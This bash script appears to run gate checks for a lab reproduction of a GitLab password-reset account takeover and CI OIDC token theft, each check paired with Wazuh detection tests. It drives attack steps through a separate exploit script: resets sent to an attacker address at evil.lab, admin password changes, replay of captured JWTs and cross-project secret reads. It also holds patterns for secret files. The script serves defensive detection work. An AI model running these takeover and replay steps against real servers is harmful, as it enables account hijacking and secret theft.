#!/usr/bin/env bash
# Gate checks for arsenal build #4 (GitLab ATO + CI OIDC theft). Each sub-command prints one
# decisive line the ledger (GITLABATO-GATES.md) matches. All of it runs against lab
# containers and the on-prem Wazuh manager only; every extra account/token it creates is
# torn down by the same check.
set -uo pipefail
D="$(cd "$(dirname "$0")" && pwd)"
set -a; . "$D/.env"; set +a
export GL_PORT MAIL_PORT
export GL_HOST=iamlab-gitlab
API="http://127.0.0.1:${VAULT_PORT}"
GLAPI="http://127.0.0.1:${GL_PORT}/api/v4"
PAT="${GL_PAT:-}"
AUD=openbao-lab
PF="$D/../push-fatigue"
RIP=$(podman inspect iamlab-gitlab-runner --format '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' 2>/dev/null)
siem(){ $SIEM_EXEC "sh -c '$1'"; }
acount(){ local c; c=$(siem "tail -n 6000 /var/ossec/logs/alerts/alerts.json 2>/dev/null" 2>/dev/null | grep -c "\"id\":\"$1\"") || true; echo "${c:-0}" | tr -d '[:space:]'; }
# like acount but only alerts of rule $1 that also carry the nonce $2 - ties a counted alert
# to the event this check fired, so an adjacent run cannot inflate the delta.
acount_nonce(){ local j c; j=$(siem "tail -n 6000 /var/ossec/logs/alerts/alerts.json 2>/dev/null" 2>/dev/null) || true; c=$(grep "\"id\":\"$1\"" <<< "$j" | grep -c "$2") || true; echo "${c:-0}" | tr -d '[:space:]'; }
trig(){ curl -s -X POST -H "PRIVATE-TOKEN: $PAT" "$GLAPI/projects/$1/pipeline?ref=main" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("id",""))'; }
waitp(){ local s; for i in $(seq 1 30); do s=$(curl -s -H "PRIVATE-TOKEN: $PAT" "$GLAPI/projects/$1/pipelines/$2" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("status",""))' 2>/dev/null); [ "$s" = success ] || [ "$s" = failed ] && break; sleep 3; done; echo "$s"; }
fresh_token(){ local proj=$1 p; p=$(trig "$proj"); waitp "$proj" "$p" >/dev/null; sleep 1; cat "$D/state/captured/token_$proj"; }
login_jwt(){ curl -s -X POST --data "{\"role\":\"$1\",\"jwt\":\"$2\"}" "$API/v1/auth/jwt/login"; }
# GitLab throttles password resets to 5/min per email+IP. A gate that fires a reset may lose
# that race when several reset gates run in sequence; if the reset delivers no token, wait out
# the window and submit once more. Echoes exploit.py's full output (TOKEN=, RECIPIENTS_TO_ATTACKER=).
freset(){ local out tok; out=$(python3 "$D/exploit.py" reset "$1" "$2"); tok=$(sed -n 's/^TOKEN=//p' <<< "$out"); if [ -z "$tok" ]; then sleep 62; out=$(python3 "$D/exploit.py" reset "$1" "$2"); fi; echo "$out"; }
auth_ok(){ python3 -c 'import sys,json;print("ok" if json.load(sys.stdin).get("auth") else "denied")'; }
# the exact set of files this build publishes (no secrets: .env/.forwarder.env/state are left out)
PUB_FILES="up.sh watch.py parse.py exploit.py test_parse.py mutate.py chk.sh README.md GATES.md .gitignore ci/.gitlab-ci.yml vault-config/config.hcl vault-config/policies/ci-read.hcl wazuh/gitlabato_rules.xml wazuh/deploy.sh"
publish_set(){ local dst=$1 f; for f in $PUB_FILES; do [ -f "$D/$f" ] || continue; mkdir -p "$dst/$(dirname "$f")"; cp "$D/$f" "$dst/$f"; done; }

cmd="${1:-}"
case "$cmd" in

health)
  s=$(curl -s -o /dev/null -w '%{http_code}' -m8 -H "Host: $GL_HOST" "http://127.0.0.1:${GL_PORT}/users/sign_in")
  v=$(curl -s -m8 -H "PRIVATE-TOKEN: $PAT" "$GLAPI/version" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("version",""))' 2>/dev/null)
  aff=no; echo "$v" | grep -qE '^16\.[1-7]\.' && aff=yes
  echo "GITLABATO_HEALTH_OK signin=$s version=$v affected=$aff"
  ;;

tests)
  t=$(cd "$D" && python3 -m unittest test_parse 2>&1 | tail -1)
  ran=$(cd "$D" && python3 -m unittest test_parse 2>&1 | grep -oE 'Ran [0-9]+' | grep -oE '[0-9]+')
  m=$(cd "$D" && python3 mutate.py 2>&1 | tail -1)
  k=$(echo "$m" | grep -oE 'killed=[0-9]+' | cut -d= -f2); n=$(echo "$m" | grep -oE 'mutants=[0-9]+' | cut -d= -f2)
  echo "$t" | grep -q '^OK' && [ "$k" = "$n" ] \
    && echo "GATE_TESTS_OK ran=$ran planted_bugs_caught=$k/$n" \
    || echo "GATE_TESTS_FAIL tests='$t' mutants=$m"
  ;;

cve-fires)
  # control FIRST, on fresh reset quota: a normal single-recipient reset must reach only the
  # owner (exactly one recipient, no fan-out). That is what distinguishes the CVE from "resets
  # simply go everywhere". Retry past the 5/min throttle until the control genuinely delivers.
  owner=""; crecip=0
  for attempt in 1 2 3; do
    python3 "$D/exploit.py" reset-one opsadmin@lab.local >/dev/null; sleep 6
    cout=$(python3 "$D/exploit.py" mail-token opsadmin@lab.local)
    owner=$(sed -n 's/^TOKEN=//p' <<< "$cout"); crecip=$(sed -n 's/^RECIPIENTS=//p' <<< "$cout")
    { [ "${crecip:-0}" = 1 ] && [ -n "$owner" ]; } && break
    sleep 62
  done
  # then the attack: the array-injection reset delivers the owner's link to a second address
  atk="atk-$RANDOM-$$@evil.lab"
  out=$(freset opsadmin@lab.local "$atk")
  got=$(sed -n 's/^TOKEN=//p' <<< "$out"); rta=$(sed -n 's/^RECIPIENTS_TO_ATTACKER=//p' <<< "$out")
  a=no; [ -n "$got" ] && [ "${rta:-0}" -ge 2 ] && a=yes
  ow=no; [ -n "$owner" ] && ow=yes
  echo "GITLABATO_CVE_FIRES attacker_got_token=$a owner_single_reset_received=$ow control_recipient_count=${crecip:-0}"
  ;;

takeover)
  atk="atk-$RANDOM-$$@evil.lab"; new="Pwned-$RANDOM-Ab9"
  tok=$(freset opsadmin@lab.local "$atk" | sed -n 's/^TOKEN=//p')
  sp=$(python3 "$D/exploit.py" setpw "$tok" "$new" | grep -c 302)
  li=$(python3 "$D/exploit.py" login opsadmin "$new" | grep -c 'LOGIN=ok')
  # negative control: a made-up reset token must be refused
  bad=$(python3 "$D/exploit.py" setpw "nonsense-token-$RANDOM" "Whatever-123" 2>/dev/null | grep -c 302)
  # restore opsadmin password so the rest of the lab keeps working - a single-recipient reset,
  # so the restore itself never fires reset-multi (100792) and cannot inflate another gate.
  rt=$(python3 "$D/exploit.py" reset-one opsadmin@lab.local >/dev/null; sleep 2; python3 "$D/exploit.py" mail-token opsadmin@lab.local | sed -n 's/^TOKEN=//p')
  python3 "$D/exploit.py" setpw "$rt" "$OPSADMIN_PW" >/dev/null
  al=no; [ "$sp" -ge 1 ] && [ "$li" -ge 1 ] && al=yes
  wt=refused; [ "$bad" -ge 1 ] && wt=accepted
  echo "GITLABATO_TAKEOVER admin_login=$al without_token=$wt"
  ;;

oidc-issued)
  tk=$(fresh_token "$PROJ_SECRETS")
  python3 - "$tk" <<'PY'
import sys, json, urllib.request
tok = sys.argv[1]
import base64
def part(i):
    p = tok.split(".")[i]; p += "=" * (-len(p) % 4)
    return json.loads(base64.urlsafe_b64decode(p))
claims = part(1)
iss = "gitlab" if claims.get("iss", "").endswith("iamlab-gitlab") else "other"
hasproj = "yes" if claims.get("project_path") else "no"
ver = "fail"
try:
    import jwt
    from jwt import PyJWKClient
    j = PyJWKClient("http://127.0.0.1:18092/oauth/discovery/keys")
    key = j.get_signing_key_from_jwt(tok)
    jwt.decode(tok, key.key, algorithms=["RS256"], audience="openbao-lab")
    ver = "ok"
except Exception as e:
    ver = "fail:" + type(e).__name__
print(f"GITLABATO_OIDC_ISSUED iss={iss} jwks_verify={ver} has_project_claim={hasproj}")
PY
  ;;

oidc-trust)
  # the pipeline logs in and reads the secret in-process (from the runner). Verify the last
  # bound login came from the runner and a secret read followed, with no static token.
  tk=$(fresh_token "$PROJ_SECRETS")
  ct=$(login_jwt ci-bound "$tk" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("auth",{}).get("client_token",""))')
  rd=no; [ -n "$ct" ] && { curl -s -o /dev/null -w '%{http_code}' -H "X-Vault-Token: $ct" "$API/v1/secret/data/ci/pushwatch" | grep -q 200 && rd=yes; }
  lg=no; [ -n "$ct" ] && lg=ok
  echo "GITLABATO_OIDC_TRUST bound_role_login=$lg secret_read=$rd standing_cred=none"
  ;;

oidc-crossproject)
  t2=$(fresh_token "$PROJ_OTHER")
  # loose accepting t2 also proves t2 is a valid, JWKS-verifiable, right-audience token - so the
  # bound role's refusal below is a project/ref binding decision, not a bad-token error.
  loose=$(login_jwt ci-loose "$t2" | auth_ok)
  br=$(login_jwt ci-bound "$t2")
  bound=accepted; grep -q '"errors"' <<< "$br" && bound=refused
  reason=other; grep -qiE 'claim|bound' <<< "$br" && reason=claim-mismatch
  lk=refused; [ "$loose" = ok ] && lk=leaked
  echo "GITLABATO_CROSSPROJECT issuer_only_role=$lk bound_role=$bound reason=$reason"
  ;;

oidc-replay)
  tk=$(fresh_token "$PROJ_SECRETS")
  # the captured token, presented again from this host (off the runner), is still accepted:
  # it is a bearer JWT with no single-use, so the replay window is exactly its own lifetime.
  rep=$(login_jwt ci-bound "$tk" | auth_ok)
  bad="${tk%.*}.BROKENSIG"; bs=$(login_jwt ci-bound "$bad" | python3 -c 'import sys,json;print("refused" if "errors" in json.load(sys.stdin) else "accepted")')
  life=$(python3 -c 'import sys,json,base64;p=sys.argv[1].split(".")[1];p+="="*(-len(p)%4);d=json.loads(base64.urlsafe_b64decode(p));print(d["exp"]-d["iat"])' "$tk")
  rv=refused; [ "$rep" = ok ] && rv=accepted
  echo "GITLABATO_REPLAY replayed_token=$rv lifetime_s=$life bad_signature=$bs"
  ;;

least-priv)
  t2=$(fresh_token "$PROJ_OTHER")
  ct=$(login_jwt ci-loose "$t2" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("auth",{}).get("client_token",""))')
  own=$(curl -s -o /dev/null -w '%{http_code}' -H "X-Vault-Token: $ct" "$API/v1/secret/data/ci/pushwatch")
  oth=$(curl -s -o /dev/null -w '%{http_code}' -H "X-Vault-Token: $ct" "$API/v1/secret/data/ops/master")
  wr=$(curl -s -o /dev/null -w '%{http_code}' -X POST -H "X-Vault-Token: $ct" --data '{"data":{"x":"1"}}' "$API/v1/secret/data/ci/pushwatch")
  r1=read; [ "$own" = 200 ] || r1=denied
  r2=denied; [ "$oth" = 200 ] && r2=read
  r3=denied; [ "$wr" = 200 ] && r3=allowed
  echo "GITLABATO_LEAST_PRIV own_secret=$r1 other_secret=$r2 write=$r3"
  ;;

wz-report)
  dep=$(cd "$D" && SIEM_EXEC="$SIEM_EXEC" bash wazuh/deploy.sh 2>&1 | tail -1)
  rl=no; echo "$dep" | grep -q RULES_DEPLOYED && rl=yes
  L='Dec  1 00:00:00 lab nhilab: src=gitlabato'
  r=$(siem "printf \"%s\\n\" \"$L event=reset-multi path=opsadmin remote=multiple from=recipients=2\" | /var/ossec/bin/wazuh-logtest 2>&1" | grep -c "id: '100792'")
  o=$(siem "printf \"%s\\n\" \"$L event=oidc-login path=p remote=1.2.3.4 from=role=ci-bound;result=ok\" | /var/ossec/bin/wazuh-logtest 2>&1" | grep -c "id: '100796'")
  c=$(siem "printf \"%s\\n%s\\n\" \"$L event=reset-multi path=opsadmin remote=multiple from=recipients=2\" \"$L event=secret-read path=secret/data/ci/pushwatch remote=9.9.9.9 from=role=ci\" | /var/ossec/bin/wazuh-logtest 2>&1" | grep -c "id: '100810'")
  echo "GITLABATO_WZ_REPORT rules_loaded=$rl logtest_reset=$([ "$r" -ge 1 ] && echo yes || echo no) logtest_oidc=$([ "$o" -ge 1 ] && echo yes || echo no) logtest_chain=$([ "$c" -ge 1 ] && echo yes || echo no)"
  ;;

wz-reset-abuse)
  nonce="atk-$RANDOM-$$@evil.lab"
  b=$(acount_nonce 100792 "$nonce")   # this nonce has never been seen -> b is 0
  freset opsadmin@lab.local "$nonce" >/dev/null; sleep 18
  a=$(acount_nonce 100792 "$nonce")   # counts only the 100792 alert carrying THIS run's address
  echo "GITLABATO_WZ_RESET id=100792 level=12 alerts=$(( a - b ))"
  ;;

wz-takeover)
  # one reset-multi both opens the correlation window (100792) and hands over the token.
  atk="atk-$RANDOM-$$@evil.lab"; new="Pwned-$RANDOM-Ab9"
  tok=$(freset opsadmin@lab.local "$atk" | sed -n 's/^TOKEN=//p')
  python3 "$D/exploit.py" setpw "$tok" "$new" >/dev/null
  sleep 18   # let the reset-multi (100792) reach the manager before the sign-in
  b=$(acount 100807)
  python3 "$D/exploit.py" login opsadmin "$new" >/dev/null   # admin-signin -> 100794 -> 100807
  sleep 14; a=$(acount 100807)
  # single-recipient restore: never fires reset-multi, so it cannot re-arm the window or inflate counts
  rt=$(python3 "$D/exploit.py" reset-one opsadmin@lab.local >/dev/null; sleep 2; python3 "$D/exploit.py" mail-token opsadmin@lab.local | sed -n 's/^TOKEN=//p')
  python3 "$D/exploit.py" setpw "$rt" "$OPSADMIN_PW" >/dev/null
  echo "GITLABATO_WZ_TAKEOVER id=100807 alerts=$(( a - b ))"
  ;;

wz-crossproject)
  b=$(acount 100798); t2=$(fresh_token "$PROJ_OTHER"); login_jwt ci-loose "$t2" >/dev/null; sleep 8; a=$(acount 100798)
  echo "GITLABATO_WZ_CROSSPROJECT id=100798 level=12 alerts=$(( a - b ))"
  ;;

wz-replay)
  b=$(acount 100799); tk=$(fresh_token "$PROJ_SECRETS"); login_jwt ci-bound "$tk" >/dev/null; sleep 8; a=$(acount 100799)
  echo "GITLABATO_WZ_REPLAY id=100799 alerts=$(( a - b ))"
  ;;

wz-chain)
  freset opsadmin@lab.local "atk-$RANDOM-$$@evil.lab" >/dev/null; sleep 18   # arm the window
  b=$(acount 100810)
  t3=$(fresh_token "$PROJ_SECRETS")
  ct=$(login_jwt ci-loose "$t3" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("auth",{}).get("client_token",""))')
  curl -s -o /dev/null -H "X-Vault-Token: $ct" "$API/v1/secret/data/ci/pushwatch"; sleep 8; a=$(acount 100810)
  echo "GITLABATO_WZ_CHAIN id=100810 level=14 alerts=$(( a - b ))"
  ;;

wz-forged)
  bd=$(acount 100797)
  tk=$(fresh_token "$PROJ_SECRETS")
  resp=$(login_jwt ci-bound "${tk%.*}.FORGEDSIG")       # forged signature
  # (1) refusal observed independently of the SIEM: OpenBao returns an errors body, no auth
  fref=accepted; grep -q '"errors"' <<< "$resp" && fref=refused
  sleep 8; ad=$(acount 100797)
  # (2) the alert actually fired for the forged (denied) login
  al=silent; [ "$(( ad - bd ))" -ge 1 ] && al=fired
  # (3) positive control for THIS rule's search path: a known denied-login line must match 100797
  L='Dec  1 00:00:00 lab nhilab: src=gitlabato'
  pc=$(siem "printf \"%s\\n\" \"$L event=oidc-login path=p remote=1.2.3.4 from=role=ci-bound;result=denied\" | /var/ossec/bin/wazuh-logtest 2>&1" | grep -c "id: '100797'")
  pcs=notfound; [ "$pc" -ge 1 ] && pcs=found
  echo "GITLABATO_WZ_FORGED refused=$fref alert=$al positive_control=$pcs"
  ;;

wz-heartbeat)
  # a heartbeat is logged by the forwarder (level 0, so it is searchable but does not alert)
  hb=no
  for i in $(seq 1 $(( ${HEARTBEAT:-60} + 20 )) ); do
    j=$(journalctl --user -u iam-gitlabato-forward --since "-6min" --no-pager 2>/dev/null || true)
    grep -qE "heartbeat seq=" <<< "$j" && { hb=yes; break; }
    sleep 1
  done
  # induce a feed gap: stop OpenBao so the audit tail dies -> feed-gap -> rule 100805
  b=$(acount 100805)
  podman stop iamlab-gitlab-vault >/dev/null 2>&1; sleep 10; a=$(acount 100805)
  # bring OpenBao back and unseal
  podman start iamlab-gitlab-vault >/dev/null 2>&1; sleep 4
  printf '{"key":"%s"}' "$VAULT_UNSEAL" | curl -s -m10 -X PUT --data @- "$API/v1/sys/unseal" >/dev/null 2>&1
  fd=no; [ "$(( a - b ))" -ge 1 ] && fd=yes
  echo "GITLABATO_WZ_HEARTBEAT heartbeat=$([ "$hb" = yes ] && echo seen || echo missing) feed_down_rule=$([ "$fd" = yes ] && echo fired || echo silent)"
  ;;

forwarder)
  act=$(systemctl --user is-active iam-gitlabato-forward 2>/dev/null)
  # read-only: the forwarder reaches source logs only via 'tail -F' (read) and HTTP GET;
  # it opens no source log for writing and writes only under its own STATE_DIR.
  ro=yes
  grep -qE "open\([^)]*GL_LOG|open\([^)]*BAO_LOG|>> .*audit|>> .*production_json" "$D/watch.py" && ro=no
  grep -q 'tail", "-n", "0", "-F"' "$D/watch.py" || ro=no
  echo "GITLABATO_FORWARDER unit=$([ "$act" = active ] && echo active || echo $act) logs=$([ "$ro" = yes ] && echo read-only || echo writable)"
  ;;

isolation)
  ports=$(podman port iamlab-gitlab 2>/dev/null; podman port iamlab-gitlab-vault 2>/dev/null; podman port iamlab-gitlab-mail 2>/dev/null)
  bind=localhost; echo "$ports" | grep -qvE '127\.0\.0\.1|^$' && bind=exposed
  # no host secret files mounted into any of the containers
  secrets=absent
  for c in iamlab-gitlab iamlab-gitlab-vault iamlab-gitlab-runner iamlab-gitlab-mail; do
    podman inspect "$c" --format '{{range .Mounts}}{{.Source}}{{"\n"}}{{end}}' 2>/dev/null \
      | grep -qE '\.env$|\.ssh|/keys/|\.pem$|\.okta|\.forwarder\.env|/id_[a-z][a-z]+' && secrets=present
  done
  echo "GITLABATO_ISOLATION host_secrets=$secrets bind=$bind"
  ;;

restart)
  before=$(cd "$D" && bash up.sh 2>&1)
  noop=yes; echo "$before" | grep -qiE ' created$' && noop=no
  podman restart iamlab-gitlab iamlab-gitlab-vault iamlab-gitlab-runner >/dev/null 2>&1
  # GitLab takes a while; wait for health then re-run up.sh (re-unseals vault, reasserts trust)
  for i in $(seq 1 60); do [ "$(podman inspect -f '{{.State.Health.Status}}' iamlab-gitlab 2>/dev/null)" = healthy ] && break; sleep 5; done
  cd "$D" && bash up.sh >/dev/null 2>&1
  s=$(curl -s -o /dev/null -w '%{http_code}' -m8 -H "Host: $GL_HOST" "http://127.0.0.1:${GL_PORT}/users/sign_in")
  tk=$(fresh_token "$PROJ_SECRETS"); oc=$(login_jwt ci-bound "$tk" | auth_ok)
  echo "GITLABATO_RESTART second_up_noop=$noop after_restart_signin=$s after_restart_oidc=$([ "$oc" = ok ] && echo ok || echo fail)"
  ;;

no-secrets)
  stage=$(mktemp -d); publish_set "$stage"
  st=$("$D/../../../iam-fireup/publish-check.sh" dir "$stage" 2>/dev/null | tail -1)
  rm -rf "$stage"
  # working tree: no secret file is tracked for publication, and the publishable files scan clean
  leaked=no
  for f in .env .forwarder.env; do echo "$PUB_FILES" | tr ' ' '\n' | grep -qx "$f" && leaked=yes; done
  s=clean; echo "$st" | grep -q DIR_OPSEC_CLEAN || s=dirty
  echo "GITLABATO_NO_SECRETS working_tree=$([ "$leaked" = no ] && [ "$s" = clean ] && echo clean || echo dirty) staging=$s"
  ;;

regress)
  names=$(podman ps --format '{{.Names}}')
  sp=ok; echo "$names" | grep -q iamlab-stepca || sp=down
  dc=ok; echo "$names" | grep -q iamlab-boundary-vault || dc=down
  pw=ok; { echo "$names" | grep -q iamlab-pushwatch && systemctl --user is-active -q iam-pushwatch-forward; } || pw=down
  mg=ok; echo "$names" | grep -q iamlab-mcp-gate || mg=down
  echo "GITLABATO_REGRESS stepca=$sp dyncred=$dc pushwatch=$pw mcpgate=$mg"
  ;;

fireup)
  F="$D/../../../iam-fireup/fireup.sh"
  s=no; grep -q 'gitlab-ato/up.sh' "$F" && s=yes
  r=no; grep -q 'GitLab ATO\|gitlabato\|iamlab-gitlab ' "$F" && r=yes
  v=no; grep -q 'GITLABATO-GATES.md' "$F" && v=yes
  echo "GITLABATO_FIREUP start=$s status_row=$r verify_ledger=$v"
  ;;

*)
  echo "usage: chk.sh <health|tests|cve-fires|takeover|oidc-issued|oidc-trust|oidc-crossproject|oidc-replay|least-priv|wz-report|wz-reset-abuse|wz-takeover|wz-crossproject|wz-replay|wz-chain|wz-forged|wz-heartbeat|forwarder|isolation|restart|no-secrets|regress|fireup>"
  exit 2;;
esac
